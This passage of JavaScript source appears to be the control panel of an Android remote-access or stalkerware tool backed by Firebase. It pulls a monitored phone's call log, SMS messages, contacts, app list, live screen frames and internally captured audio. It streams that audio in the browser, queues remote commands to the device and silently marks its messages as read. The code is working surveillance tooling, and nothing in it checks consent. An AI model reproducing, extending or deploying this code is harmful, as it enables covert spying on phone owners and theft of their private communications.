  const basePath = hasDevicesWrapper ? 'devices' : '';
  const uids = Object.keys(sourceMap)
    .filter((uid) => {
      if (!hasDevicesWrapper && RESERVED_ROOT_COLLECTIONS.has(String(uid).toLowerCase())) {
        return false;
      }
      return Boolean(sourceMap[uid]);
    })
    .sort((a, b) => a.localeCompare(b));

  return { basePath, uids };
}

function scheduleDirectoryRefresh(token) {
  if (state.directoryRefreshTimer) {
    clearTimeout(state.directoryRefreshTimer);
  }
  state.directoryRefreshTimer = setTimeout(() => {
    if (token !== state.directoryBootToken || !state.unlocked) return;
    if (!state.activeUid) {
      void refreshDirectoryKeysOnly();
    } else {
      scheduleDirectoryRefresh(token);
    }
  }, 15000);
}

async function refreshDirectoryKeysOnly() {
  if (!state.unlocked) return;
  const token = state.directoryBootToken;
  try {
    const { basePath, uids } = await resolveShallowDeviceDirectory();
    if (token !== state.directoryBootToken || !state.unlocked) return;
    const prevById = new Map(state.devices.map((d) => [d.id, d]));
    const prevIds = new Set(prevById.keys());
    const changedList =
      state.uidBasePath !== basePath ||
      uids.length !== prevIds.size ||
      uids.some((id) => !prevIds.has(id));

    state.uidBasePath = basePath;
    if (changedList) {
      const nextDevices = uids.map((uid) => prevById.get(uid) || { id: uid, deviceName: uid });
      state.devices = nextDevices;
      renderDeviceUidList();

      const addedUids = uids.filter((uid) => !prevById.has(uid));
      if (addedUids.length > 0) {
        await Promise.all(
          addedUids.map(async (uid) => {
            const devName = await fetchDeviceNameLight(uid);
            if (token !== state.directoryBootToken || !state.unlocked) return;
            const entry = state.devices.find((d) => d.id === uid);
            if (entry) entry.deviceName = devName || uid;
          })
        );
        if (token === state.directoryBootToken && !state.activeUid && state.unlocked) {
          renderDeviceUidList();
        }
      }
    }
    scheduleDirectoryRefresh(token);
  } catch {
    scheduleDirectoryRefresh(token);
  }
}

function bootRtdbDirectoryLegacyFullRoot() {
  const rtdb = getRtdb();
  const rootRef = ref(rtdb, '/');
  state.directoryLoadPercent = 45;
  state.directoryLoadLabel = 'Reading device list...';
  updateDirectoryLoadingDom();

  state.rootUnsub = onValue(
    rootRef,
    (snapshot) => {
      state.directoryLoadPercent = 100;
      state.loadingDevices = false;
      state.rtdbError = '';
      const val = snapshot.val();
      if (!val || typeof val !== 'object') {
        state.uidBasePath = '';
        state.devices = [];
      } else {
        const hasDevicesWrapper =
          val.devices &&
          typeof val.devices === 'object' &&
          !val.devices.status &&
          !val.devices.calllog &&
          !val.devices.messages;
        state.uidBasePath = hasDevicesWrapper ? 'devices' : '';
        const sourceMap = hasDevicesWrapper ? val.devices : val;
        state.devices = Object.entries(sourceMap)
          .filter(([uid, node]) => {
            if (!node || typeof node !== 'object') return false;
            if (!hasDevicesWrapper && RESERVED_ROOT_COLLECTIONS.has(String(uid).toLowerCase())) {
              return false;
            }
            return true;
          })
          .map(([uid, node]) => {
            const st = normalizeStatusNode(uid, node);
            return { id: uid, deviceName: st.deviceName || uid };
          })
          .sort((a, b) => a.id.localeCompare(b.id));
      }
      renderAll();
    },
    (error) => {
      state.loadingDevices = false;
      state.rtdbError = error.message || 'Realtime Database read failed.';
      handleRtdbError(error, OperationType.LIST, '/');
      showErrorBanner(state.rtdbError);
      renderAll();
    }
  );
}

async function bootRtdbDirectory() {
  clearRootListener();
  clearDeviceListener();
  const token = state.directoryBootToken;
  state.loadingDevices = true;
  state.directoryLoadPercent = 10;
  state.directoryLoadLabel = 'Connecting to database...';
  state.rtdbError = '';
  renderAll();

  try {
    const { basePath, uids } = await resolveShallowDeviceDirectory((pct, label) => {
      if (token !== state.directoryBootToken) return;
      state.directoryLoadPercent = Math.min(55, pct);
      state.directoryLoadLabel = label;
      updateDirectoryLoadingDom();
    });
    if (token !== state.directoryBootToken) return;

    state.uidBasePath = basePath;
    const deviceEntries = uids.map((uid) => ({ id: uid, deviceName: uid }));

    if (uids.length > 0) {
      state.directoryLoadPercent = 60;
      state.directoryLoadLabel = 'Loading device names...';
      updateDirectoryLoadingDom();

      let doneNames = 0;
      await Promise.all(
        deviceEntries.map(async (entry) => {
          const name = await fetchDeviceNameLight(entry.id);
          if (token !== state.directoryBootToken) return;
          entry.deviceName = name || entry.id;
          doneNames += 1;
          state.directoryLoadPercent = Math.min(98, Math.round(60 + (doneNames / deviceEntries.length) * 38));
          updateDirectoryLoadingDom();
        })
      );
      if (token !== state.directoryBootToken) return;
    }

    state.directoryLoadPercent = 100;
    state.directoryLoadLabel = 'Device list loaded';
    updateDirectoryLoadingDom();

    state.loadingDevices = false;
    state.rtdbError = '';
    state.devices = deviceEntries;
    renderAll();

    scheduleDirectoryRefresh(token);
  } catch {
    if (token !== state.directoryBootToken) return;
    bootRtdbDirectoryLegacyFullRoot();
  }
}

function applyLoadedDeviceSnapshot(deviceUid, node) {
  state.rawUidNode = node;
  if (node && typeof node === 'object') {
    state.status = normalizeStatusNode(deviceUid, node);
    state.calllog = normalizeCallLog(node);
    state.messages = normalizeMessages(node);
    state.contacts = normalizeContacts(node);
    state.apps = normalizeApps(node);
    state.commands = normalizeCommands(node);
    state.screenData = normalizeScreenNode(node);
    state.screenControl = normalizeScreenControlNode(node);
    state.permissions = normalizePermissionsNode(node);
    if (!state.screenFrameConfigDirty) {
      const rawDelay =
        node?.screen?.frameDelayMs ??
        node?.screen?.delayMs ??
        node?.screenControl?.frameDelayMs ??
        node?.screenControl?.delayMs;
      const rawQuality =
        node?.screen?.imageQuality ??
        node?.screen?.quality ??
        node?.screenControl?.imageQuality ??
        node?.screenControl?.quality;
      if (rawDelay !== undefined && rawDelay !== null && rawDelay !== '' && Number.isFinite(Number(rawDelay))) {
        state.screenFrameDelayMs = clampFrameDelayMs(rawDelay);
      }
      if (rawQuality !== undefined && rawQuality !== null && rawQuality !== '' && Number.isFinite(Number(rawQuality))) {
        state.screenImageQuality = clampImageQuality(rawQuality);
      }
    }
    if (!state.rawAudioNode && (node?.InternalAudio || node?.internalAudio)) {
      processInternalAudioSnapshot(node.InternalAudio || node.internalAudio);
    }
    void trimExcessCommandsOnServer(deviceUid, node);
  } else {
    state.status = null;
    state.calllog = [];
    state.messages = [];
    state.contacts = [];
    state.apps = [];
    state.commands = [];
    state.screenData = null;
    state.screenControl = null;
    state.permissions = null;
  }
}

const DEVICE_CHILD_PRIORITY = [
  'status',
  'permissions',
  'screenControl',
  'screen_control',
  'control',
  'commands',
  'command',
  'cmd',
  'calllog',
  'callLog',
  'calls',
  'messages',
  'msg',
  'MSG',
  'sms',
  'contacts',
  'contact',
  'apps',
  'applist',
  'appList',
  'screen',
  'screenshot',
  'screenShot',
  'liveScreen',
  'display',
];

const DEVICE_FLAT_STATUS_KEYS = new Set([
  'deviceName',
  'device_name',
  'name',
  'model',
  'osVersion',
  'os',
  'androidVersion',
  'batteryLevel',
  'battery',
  'batry',
  'level',
  'isCharging',
  'charging',
  'online',
  'lastSeen',
  'updatedAt',
  'networkType',
  'network',
  'signalStrength',
  'wifiConnected',
  'wifi',
  'wifiName',
  'ssid',
  'bluetoothOn',
  'bluetooth',
  'screenWidth',
  'screenHeight',
]);

const DEVICE_ALLOWED_CHILD_KEYS = new Set(DEVICE_CHILD_PRIORITY);

function applyDeviceChildSlice(deviceUid, childKey, val) {
  if (!state.rawUidNode || typeof state.rawUidNode !== 'object') {
    state.rawUidNode = {};
  }
  if (val === null || val === undefined) {
    delete state.rawUidNode[childKey];
  } else {
    state.rawUidNode[childKey] = val;
  }

  const node = state.rawUidNode;
  const k = String(childKey);
  if (k === 'status' || DEVICE_FLAT_STATUS_KEYS.has(k)) {
    state.status = normalizeStatusNode(deviceUid, node);
    if (k === 'status') {
      state.permissions = normalizePermissionsNode(node);
      state.screenData = normalizeScreenNode(node);
    }
  } else if (['calllog', 'callLog', 'calls'].includes(k)) {
    state.calllog = normalizeCallLog(node);
  } else if (['messages', 'msg', 'MSG', 'sms'].includes(k)) {
    state.messages = normalizeMessages(node);
  } else if (['contacts', 'contact'].includes(k)) {
    state.contacts = normalizeContacts(node);
  } else if (['apps', 'applist', 'appList'].includes(k)) {
    state.apps = normalizeApps(node);
  } else if (['commands', 'command', 'cmd'].includes(k)) {
    state.commands = normalizeCommands(node);
    void trimExcessCommandsOnServer(deviceUid, node);
  } else if (['screen', 'screenshot', 'screenShot', 'liveScreen', 'display'].includes(k)) {
    state.screenData = normalizeScreenNode(node);
    if (!state.screenFrameConfigDirty) {
      const rawDelay = node?.screen?.frameDelayMs ?? node?.screen?.delayMs;
      const rawQuality = node?.screen?.imageQuality ?? node?.screen?.quality;
      if (rawDelay !== undefined && rawDelay !== null && rawDelay !== '' && Number.isFinite(Number(rawDelay))) {
        state.screenFrameDelayMs = clampFrameDelayMs(rawDelay);
      }
      if (rawQuality !== undefined && rawQuality !== null && rawQuality !== '' && Number.isFinite(Number(rawQuality))) {
        state.screenImageQuality = clampImageQuality(rawQuality);
      }
    }
  } else if (['screenControl', 'screen_control', 'control'].includes(k)) {
    state.screenControl = normalizeScreenControlNode(node);
    if (!state.screenFrameConfigDirty) {
      const rawDelay = node?.screenControl?.frameDelayMs ?? node?.screenControl?.delayMs;
      const rawQuality = node?.screenControl?.imageQuality ?? node?.screenControl?.quality;
      if (rawDelay !== undefined && rawDelay !== null && rawDelay !== '' && Number.isFinite(Number(rawDelay))) {
        state.screenFrameDelayMs = clampFrameDelayMs(rawDelay);
      }
      if (rawQuality !== undefined && rawQuality !== null && rawQuality !== '' && Number.isFinite(Number(rawQuality))) {
        state.screenImageQuality = clampImageQuality(rawQuality);
      }
    }
  } else if (k === 'permissions') {
    state.permissions = normalizePermissionsNode(node);
  }
}

function attachRealtimeDeviceListeners(deviceUid, loadToken, childKeys = null) {
  const rtdb = getRtdb();
  const keysToSubscribe = Array.isArray(childKeys) && childKeys.length > 0
    ? Array.from(new Set([...childKeys, 'status', 'screen', 'screenControl', 'commands', 'permissions']))
    : ['status', 'permissions', 'screenControl', 'commands', 'calllog', 'messages', 'contacts', 'apps', 'screen'];

  let pendingFallbackKeys = new Set(keysToSubscribe);

  keysToSubscribe.forEach((childKey) => {
    const childPath = devicePath(deviceUid, childKey);
    let skipInitial = Array.isArray(childKeys) && childKeys.includes(childKey);

    const unsub = onValue(
      ref(rtdb, childPath),
      (snapshot) => {
        if (loadToken !== state.deviceLoadToken || state.activeUid !== deviceUid) return;
        const val = snapshot.val();
        if (skipInitial) {
          skipInitial = false;
          // Keep freshly fetched value unless server already pushed an update
          if (JSON.stringify(val) === JSON.stringify(state.rawUidNode?.[childKey] ?? null)) {
            return;
          }
        }
        applyDeviceChildSlice(deviceUid, childKey, val);

        if (state.deviceLoading) {
          pendingFallbackKeys.delete(childKey);
          const doneCount = keysToSubscribe.length - pendingFallbackKeys.size;
          state.deviceLoadPercent = Math.min(98, Math.max(state.deviceLoadPercent, Math.round(20 + (doneCount / keysToSubscribe.length) * 78)));
          updateDeviceLoadingDom();
          if (pendingFallbackKeys.size === 0) {
            if (state.deviceLoadFallbackTimer) {
              clearInterval(state.deviceLoadFallbackTimer);
              state.deviceLoadFallbackTimer = null;
            }
            state.deviceLoadPercent = 100;
            state.deviceLoadLabel = 'Device ready';
            updateDeviceLoadingDom();
            state.deviceLoading = false;
            renderAll();
          }
        } else {
          renderAll();
        }
      },
      (error) => {
        if (loadToken !== state.deviceLoadToken || state.activeUid !== deviceUid) return;
        handleRtdbError(error, OperationType.GET, `/${childPath}`);
        if (state.deviceLoading) {
          pendingFallbackKeys.delete(childKey);
          if (pendingFallbackKeys.size === 0) {
            state.deviceLoading = false;
            renderAll();
          }
        }
      }
    );
    state.deviceChildUnsubs.push(unsub);
  });

  const audioPath = `InternalAudio/${deviceUid}`;
  state.audioUnsub = onValue(
    ref(rtdb, audioPath),
    (snapshot) => {
      if (loadToken !== state.deviceLoadToken || state.activeUid !== deviceUid) return;
      state.rawAudioNode = snapshot.val();
      processInternalAudioSnapshot(getEffectiveAudioMap());
      const inspectorModal = document.getElementById('rtdb-inspector-modal');
      if (inspectorModal && !inspectorModal.classList.contains('hidden') && state.inspectorTab === 'internalAudio') {
        renderDeviceOverviewAndInspector();
      }
    },
    (error) => {
      handleRtdbError(error, OperationType.GET, `/${audioPath}`);
    }
  );
}

async function loadSelectedDeviceWithProgress(deviceUid, loadToken, signal) {
  const targetPath = devicePath(deviceUid);
  try {
    state.deviceLoadPercent = 8;
    state.deviceLoadLabel = 'Checking device UID children...';
    updateDeviceLoadingDom();

    const childMap = await fetchRtdbShallow(targetPath, 8000, signal);
    if (loadToken !== state.deviceLoadToken || state.activeUid !== deviceUid) return;

    if (!childMap || typeof childMap !== 'object') {
      state.deviceLoadPercent = 100;
      state.deviceLoadLabel = 'Device ready';
      updateDeviceLoadingDom();
      applyLoadedDeviceSnapshot(deviceUid, null);
      state.deviceLoading = false;
      renderAll();
      attachRealtimeDeviceListeners(deviceUid, loadToken, []);
      return;
    }

    const weightMap = {
      status: 6,
      permissions: 5,
      screenControl: 4,
      screen_control: 4,
      control: 4,
      commands: 4,
      command: 4,
      cmd: 4,
      calllog: 12,
      callLog: 12,
      calls: 12,
      messages: 15,
      msg: 15,
      MSG: 15,
      sms: 15,
      contacts: 12,
      contact: 12,
      apps: 15,
      applist: 15,
      appList: 15,
      screen: 28,
      screenshot: 28,
      screenShot: 28,
      liveScreen: 28,
      display: 28,
    };

    const allKeys = Object.keys(childMap).filter(
      (k) => DEVICE_ALLOWED_CHILD_KEYS.has(k) || DEVICE_FLAT_STATUS_KEYS.has(k)
    );
    allKeys.sort((a, b) => {
      const ia = DEVICE_CHILD_PRIORITY.indexOf(a);
      const ib = DEVICE_CHILD_PRIORITY.indexOf(b);
      if (ia !== -1 && ib !== -1) return ia - ib;
      if (ia !== -1) return -1;
      if (ib !== -1) return 1;
      return a.localeCompare(b);
    });

    if (allKeys.length === 0) {
      state.deviceLoadPercent = 100;
      state.deviceLoadLabel = 'Device ready';
      updateDeviceLoadingDom();
      applyLoadedDeviceSnapshot(deviceUid, {});
      state.deviceLoading = false;
      renderAll();
      attachRealtimeDeviceListeners(deviceUid, loadToken, []);
      return;
    }

    const weights = allKeys.map((k) => weightMap[k] || 2);
    const totalWeight = weights.reduce((sum, w) => sum + w, 0) || 1;
    let completedWeight = 0;
    const assembledNode = {};

    state.deviceLoadPercent = 15;
    state.deviceLoadLabel = `Loading ${allKeys[0]}...`;
    updateDeviceLoadingDom();

    for (let i = 0; i < allKeys.length; i++) {
      if (loadToken !== state.deviceLoadToken || state.activeUid !== deviceUid) return;
      const key = allKeys[i];
      const weight = weights[i];
      state.deviceLoadLabel = `Loading ${key}...`;
      updateDeviceLoadingDom();

      const val = await fetchRtdbJsonWithProgress(
        devicePath(deviceUid, key),
        signal,
        (nodeRatio) => {
          if (loadToken !== state.deviceLoadToken || state.activeUid !== deviceUid) return;
          const pct = 15 + ((completedWeight + weight * nodeRatio) / totalWeight) * 82;
          state.deviceLoadPercent = Math.min(97, Math.max(state.deviceLoadPercent, Math.round(pct)));
          updateDeviceLoadingDom();
        }
      );
      if (loadToken !== state.deviceLoadToken || state.activeUid !== deviceUid) return;
      if (val !== undefined) {
        assembledNode[key] = val;
      }
      completedWeight += weight;
      state.deviceLoadPercent = Math.min(97, Math.round(15 + (completedWeight / totalWeight) * 82));
      updateDeviceLoadingDom();
    }

    applyLoadedDeviceSnapshot(deviceUid, assembledNode);
    state.deviceLoadPercent = 100;
    state.deviceLoadLabel = 'Device ready';
    updateDeviceLoadingDom();

    await new Promise((resolve) => setTimeout(resolve, 110));
    if (loadToken !== state.deviceLoadToken || state.activeUid !== deviceUid) return;

    state.deviceLoading = false;
    renderAll();
    attachRealtimeDeviceListeners(deviceUid, loadToken, allKeys);
  } catch (err) {
    if (signal.aborted || loadToken !== state.deviceLoadToken || state.activeUid !== deviceUid) return;
    state.deviceLoadPercent = Math.max(state.deviceLoadPercent, 20);
    state.deviceLoadLabel = 'Syncing device children...';
    updateDeviceLoadingDom();
    if (state.deviceLoadFallbackTimer) clearInterval(state.deviceLoadFallbackTimer);
    state.deviceLoadFallbackTimer = setInterval(() => {
      if (!state.deviceLoading || loadToken !== state.deviceLoadToken) {
        clearInterval(state.deviceLoadFallbackTimer);
        state.deviceLoadFallbackTimer = null;
        return;
      }
      state.deviceLoadPercent = Math.min(92, state.deviceLoadPercent + 7);
      updateDeviceLoadingDom();
    }, 180);
    attachRealtimeDeviceListeners(deviceUid, loadToken, null);
  }
}

function selectDeviceUid(deviceUid) {
  if (!deviceUid) return;
  clearDeviceListener();

  const loadToken = state.deviceLoadToken;
  const controller = new AbortController();
  state.deviceLoadAbortController = controller;

  state.activeUid = deviceUid;
  state.deviceLoading = true;
  state.deviceLoadPercent = 5;
  state.deviceLoadLabel = 'Connecting to device...';
  state.rawUidNode = null;
  state.rawAudioNode = null;
  state.seenAudioKeys.clear();
  state.audioSessionPrimed = false;
  state.audioChunkCount = 0;
  state.audioMeta = null;
  state.status = null;
  state.calllog = [];
  state.messages = [];
  state.contacts = [];
  state.apps = [];
  state.commands = [];
  state.screenData = null;
  state.screenControl = null;
  state.permissions = null;
  state.screenSizeMode = 'normal';
  state.castStep = 'idle';
  state.screenFrameDelayMs = 350;
  state.screenImageQuality = 60;
  state.screenFrameConfigDirty = false;
  state.lastTapMarker = null;
  state.swipeTrail = null;
  if (state.frameSwapTimer) {
    clearTimeout(state.frameSwapTimer);
    state.frameSwapTimer = null;
  }
  state.frameSwapToken += 1;
  state.lastCommittedFrameSrc = '';
  state.latestPendingFrameSrc = '';
  state.activeThreadPhone = null;
  state.expandedContactId = null;
  state.screen = 'home';
  state.screenHistory = [];
  renderAll();

  void loadSelectedDeviceWithProgress(deviceUid, loadToken, controller.signal);
}

// --- Live InternalAudio Web Audio Player ---
function getEffectiveAudioMap() {
  if (state.rawAudioNode && typeof state.rawAudioNode === 'object') {
    return state.rawAudioNode;
  }
  const fallback = state.rawUidNode?.InternalAudio || state.rawUidNode?.internalAudio;
  return fallback && typeof fallback === 'object' ? fallback : null;
}

function getSoundToggleVisuals() {
  const isActive = state.soundEnabled && Date.now() - state.audioLastActiveAt < 2800;
  if (!state.soundEnabled) {
    return {
      text: '🔇',
      title: 'Sound muted (tap to unmute InternalAudio)',
      cls: 'bg-[#111520] border-slate-700 text-slate-400 hover:text-white',
    };
  }
  if (state.audioNeedsGesture) {
    return {
      text: '🔇 Tap',
      title: 'Tap to unlock browser audio playback',
      cls: 'bg-amber-500/20 border-amber-400/50 text-amber-300 hover:bg-amber-500/30',
    };
  }
  if (isActive) {
    return {
      text: '🔊 Live',
      title: 'InternalAudio playing with screen (tap to mute)',
      cls: 'bg-emerald-500/20 border-emerald-400/50 text-emerald-300 hover:bg-emerald-500/30',
    };
  }
  return {
    text: '🔊',
    title: 'InternalAudio enabled (tap to mute)',
    cls: 'bg-blue-600/20 border-blue-500/45 text-sky-300 hover:bg-blue-600/30',
  };
}

function updateAudioButtonDom() {
  const btn = document.getElementById('btn-screen-sound-toggle');
  if (!btn) return;
  const v = getSoundToggleVisuals();
  btn.textContent = v.text;
  btn.title = v.title;
  btn.className = `px-1.5 py-1 text-[10px] sm:text-[11px] font-mono-tabular font-semibold border rounded-lg cursor-pointer transition-colors ${v.cls}`;
}

function getOrCreateAudioContext() {
  const AudioCtx = window.AudioContext || window.webkitAudioContext;
  if (!AudioCtx) return null;
  if (!state.audioCtx || state.audioCtx.state === 'closed') {
    try {
      state.audioCtx = new AudioCtx({ latencyHint: 'interactive' });
      state.audioGainNode = state.audioCtx.createGain();
      state.audioGainNode.gain.value = 1;
      state.audioGainNode.connect(state.audioCtx.destination);
      state.audioNextPlayTime = 0;
    } catch {
      return null;
    }
  }
  return state.audioCtx;
}

function stopAudioPlayback() {
  for (const src of state.audioActiveSources) {
    try {
      src.onended = null;
      src.stop();
      src.disconnect();
    } catch {
      // Ignore already-stopped nodes
    }
  }
  state.audioActiveSources.clear();
  state.audioNextPlayTime = 0;
  state.audioSessionPrimed = false;
  state.audioLastActiveAt = 0;
  updateAudioButtonDom();
}

function unlockScreenAudioContext(reprocess = false) {
  if (!state.soundEnabled) return;
  const ctx = getOrCreateAudioContext();
  if (!ctx) return;
  if (ctx.state === 'suspended') {
    ctx
      .resume()
      .then(() => {
        state.audioNeedsGesture = false;
        updateAudioButtonDom();
        if (reprocess || state.screen === 'screen') {
          processInternalAudioSnapshot(getEffectiveAudioMap());
        }
      })
      .catch(() => {
        state.audioNeedsGesture = true;
        updateAudioButtonDom();
      });
  } else {
    state.audioNeedsGesture = false;
    updateAudioButtonDom();
    if (reprocess && state.screen === 'screen') {
      processInternalAudioSnapshot(getEffectiveAudioMap());
    }
  }
}

function decodeBase64ToBytes(rawB64) {
  if (typeof rawB64 !== 'string') return null;
  const cleanB64 = rawB64.replace(/^data:[^;]+;base64,/, '').replace(/\s+/g, '');
  if (cleanB64.length < 4) return null;
  try {
    const binary = atob(cleanB64);
    const len = binary.length;
    const bytes = new Uint8Array(len);
    for (let i = 0; i < len; i += 1) {
      bytes[i] = binary.charCodeAt(i);
    }
    return bytes;
  } catch {
    return null;
  }
}

function buildPcmAudioBuffer(ctx, bytes, format, sampleRate, channels) {
  const safeChannels = Math.max(1, Math.min(2, Math.round(Number(channels) || 2)));
  const safeRate = Math.max(8000, Math.min(96000, Math.round(Number(sampleRate) || 44100)));
  const fmt = String(format || 'pcm_s16le').toLowerCase();

  if (fmt === 'pcm_f32le' || fmt === 'float32' || fmt === 'f32le') {
    const totalFloats = Math.floor(bytes.byteLength / 4);
    const frameCount = Math.floor(totalFloats / safeChannels);
    if (frameCount <= 0) return null;
    const buf = ctx.createBuffer(safeChannels, frameCount, safeRate);
    const view = new DataView(bytes.buffer, bytes.byteOffset, bytes.byteLength);
    for (let ch = 0; ch < safeChannels; ch += 1) {
      const channelData = buf.getChannelData(ch);
      for (let i = 0; i < frameCount; i += 1) {
        const offset = (i * safeChannels + ch) * 4;
        channelData[i] = Math.max(-1, Math.min(1, view.getFloat32(offset, true)));
      }
    }
    return buf;
  }

  if (fmt === 'pcm_u8' || fmt === 'uint8' || fmt === 'u8') {
    const frameCount = Math.floor(bytes.byteLength / safeChannels);
    if (frameCount <= 0) return null;
    const buf = ctx.createBuffer(safeChannels, frameCount, safeRate);
    for (let ch = 0; ch < safeChannels; ch += 1) {
      const channelData = buf.getChannelData(ch);
      for (let i = 0; i < frameCount; i += 1) {
        channelData[i] = (bytes[i * safeChannels + ch] - 128) / 128;
      }
    }
    return buf;
  }

  // Default: pcm_s16le (16-bit signed little-endian PCM)
  const totalSamples = Math.floor(bytes.byteLength / 2);
  const frameCount = Math.floor(totalSamples / safeChannels);
  if (frameCount <= 0) return null;
  const buf = ctx.createBuffer(safeChannels, frameCount, safeRate);
  const view = new DataView(bytes.buffer, bytes.byteOffset, bytes.byteLength);
  for (let ch = 0; ch < safeChannels; ch += 1) {
    const channelData = buf.getChannelData(ch);
    for (let i = 0; i < frameCount; i += 1) {
      const offset = (i * safeChannels + ch) * 2;
      const sample = view.getInt16(offset, true);
      channelData[i] = sample < 0 ? sample / 32768 : sample / 32767;
    }
  }
  return buf;
}

function scheduleAudioBuffer(ctx, audioBuffer) {
  if (!audioBuffer || state.screen !== 'screen' || !state.soundEnabled || !state.activeUid) return;
  if (ctx.state !== 'running') {
    state.audioNeedsGesture = true;
    updateAudioButtonDom();
    return;
  }
  const now = ctx.currentTime;
  if (state.audioNextPlayTime < now || state.audioNextPlayTime - now > 0.65) {
    state.audioNextPlayTime = now + 0.035;
  }
  const src = ctx.createBufferSource();
  src.buffer = audioBuffer;
  src.connect(state.audioGainNode || ctx.destination);
  state.audioActiveSources.add(src);
  src.onended = () => {
    state.audioActiveSources.delete(src);
    try {
      src.disconnect();
    } catch {
      // Ignore
    }
  };
  try {
    src.start(state.audioNextPlayTime);
    state.audioNextPlayTime += audioBuffer.duration;
  } catch {
    state.audioActiveSources.delete(src);
  }
}

function processInternalAudioSnapshot(audioMap) {
  if (!state.activeUid || state.screen !== 'screen' || !state.soundEnabled) return;
  if (!audioMap || typeof audioMap !== 'object') return;

  const entries = Object.entries(audioMap)
    .filter(([, item]) => item && typeof item === 'object' && typeof item.base64 === 'string' && item.base64.trim().length > 0)
    .map(([id, item]) => ({
      id,
      base64: item.base64,
      format: String(item.format || 'pcm_s16le').toLowerCase(),
      sampleRate: Number(item.sampleRate) || 44100,
      channels: Number(item.channels) || 2,
      timestamp: Number(item.timestamp) || 0,
    }))
    .sort((a, b) => (a.timestamp !== b.timestamp ? a.timestamp - b.timestamp : a.id.localeCompare(b.id)));

  if (entries.length === 0) return;

  let unseen = entries.filter((chunk) => !state.seenAudioKeys.has(chunk.id));
  if (unseen.length === 0) return;

  if (!state.audioSessionPrimed) {
    state.audioSessionPrimed = true;
    if (unseen.length > 3) {
      const skipped = unseen.slice(0, unseen.length - 3);
      for (const item of skipped) state.seenAudioKeys.add(item.id);
      unseen = unseen.slice(-3);
    }
  }

  const ctx = getOrCreateAudioContext();
  if (!ctx) return;

  if (ctx.state === 'suspended') {
    state.audioNeedsGesture = true;
    updateAudioButtonDom();
    ctx
      .resume()
      .then(() => {
        state.audioNeedsGesture = false;
        updateAudioButtonDom();
        if (state.screen === 'screen' && state.soundEnabled) {
          processInternalAudioSnapshot(getEffectiveAudioMap());
        }
      })
      .catch(() => {
        state.audioNeedsGesture = true;
        updateAudioButtonDom();
      });
    return;
  }

  state.audioNeedsGesture = false;

  for (const chunk of unseen) {
    state.seenAudioKeys.add(chunk.id);
    if (state.seenAudioKeys.size > 300) {
      const oldestKey = state.seenAudioKeys.values().next().value;
      if (oldestKey !== undefined) state.seenAudioKeys.delete(oldestKey);
    }

    const bytes = decodeBase64ToBytes(chunk.base64);
    if (!bytes) continue;

    state.audioChunkCount += 1;
    state.audioLastActiveAt = Date.now();
    state.audioMeta = {
      format: chunk.format,
      sampleRate: chunk.sampleRate,
      channels: chunk.channels,
      timestamp: chunk.timestamp,
    };

    const isPcm = !chunk.format || chunk.format.startsWith('pcm') || chunk.format === 's16le' || chunk.format === 'f32le' || chunk.format === 'u8';
    if (isPcm) {
      const buf = buildPcmAudioBuffer(ctx, bytes, chunk.format, chunk.sampleRate, chunk.channels);
      scheduleAudioBuffer(ctx, buf);
    } else {
      const copyBuf = bytes.buffer.slice(bytes.byteOffset, bytes.byteOffset + bytes.byteLength);
      state.audioDecodeChain = state.audioDecodeChain
        .then(() => ctx.decodeAudioData(copyBuf))
        .then((decoded) => scheduleAudioBuffer(ctx, decoded))
        .catch(() => {
          // Ignore malformed encoded chunk
        });
    }
  }

  updateAudioButtonDom();
}

// --- RTDB Helpers ---
async function markThreadRead(phoneNumber) {
  if (!state.activeUid || !phoneNumber) return;
  const msgKey = resolveCollectionKey(state.rawUidNode, ['messages', 'msg', 'MSG', 'sms'], 'messages');
  const unreadDocs = state.messages.filter((m) => m.phoneNumber === phoneNumber && m.unread === true);
  const rtdb = getRtdb();
  for (const m of unreadDocs) {
    const msgPath = devicePath(state.activeUid, `${msgKey}/${m.id}`);
    try {
      await update(ref(rtdb, msgPath), { unread: false });
    } catch (err) {
      handleRtdbError(err, OperationType.UPDATE, msgPath);
    }
  }
}

async function trimExcessCommandsOnServer(uid, uidNode) {
  if (!uid || !uidNode || state.trimmingCommands) return;
  const cmdKey = resolveCollectionKey(uidNode, ['commands', 'command', 'cmd'], 'commands');
  const rawNode = uidNode?.[cmdKey];
  const sorted = getSortedCommandIds(rawNode);
  if (sorted.length <= MAX_COMMAND_QUEUE) return;

  const stale = sorted.slice(MAX_COMMAND_QUEUE);
  const pruneMap = {};
  for (const item of stale) {
    pruneMap[item.id] = null;
  }
  const cmdPath = devicePath(uid, cmdKey);
  state.trimmingCommands = true;
  try {
    await update(ref(getRtdb(), cmdPath), pruneMap);
  } catch (err) {
    handleRtdbError(err, OperationType.DELETE, cmdPath);
  } finally {
    state.trimmingCommands = false;
  }
}

async function pushCommandCapped(cmdKey, cmdPath, commandPayload, maxKeep = MAX_COMMAND_QUEUE) {
  const rtdb = getRtdb();
  const listRef = ref(rtdb, cmdPath);
  const newKey = push(listRef).key;
  if (!newKey) return;

  const updatesObj = {
    [newKey]: commandPayload,
  };
  const existingSorted = getSortedCommandIds(state.rawUidNode?.[cmdKey]);
  const staleEntries = existingSorted.slice(Math.max(0, maxKeep - 1));
  for (const entry of staleEntries) {
    updatesObj[entry.id] = null;
  }

  await update(listRef, updatesObj);
}

async function sendDeviceCommand({ command, target = 'all', payload = '' }) {
  if (!state.activeUid) return;
  const safeCommand = cleanText(command, 64).toUpperCase().replace(/\s+/g, '_');
  if (!safeCommand) return;
  const safeTarget = cleanText(target || 'all', 32).toLowerCase();
  const safePayload = cleanText(payload, 500);
  const cmdKey = resolveCollectionKey(state.rawUidNode, ['commands', 'command', 'cmd'], 'commands');
  const path = devicePath(state.activeUid, cmdKey);
  try {
    await pushCommandCapped(cmdKey, path, {
      command: safeCommand,
      target: safeTarget,
      payload: safePayload,
      status: 'pending',
      timestampLabel: formatNowLabel(),
      createdAt: Date.now(),
    });
    showPhoneToast('Command Sent', `${safeCommand} → /${path}`);
  } catch (err) {
    handleRtdbError(err, OperationType.CREATE, path);
    showErrorBanner(err.message);
  }
}

async function updateCommandStatus(commandId, nextStatus) {
  if (!state.activeUid || !commandId) return;
  const cmdKey = resolveCollectionKey(state.rawUidNode, ['commands', 'command', 'cmd'], 'commands');
  const path = devicePath(state.activeUid, `${cmdKey}/${commandId}`);
  const safeStatus = ['pending', 'executed', 'failed'].includes(nextStatus) ? nextStatus : 'executed';
  try {
    await update(ref(getRtdb(), path), {
      status: safeStatus,
      updatedAt: Date.now(),
    });
  } catch (err) {
    handleRtdbError(err, OperationType.UPDATE, path);
    showErrorBanner(err.message);
  }
}

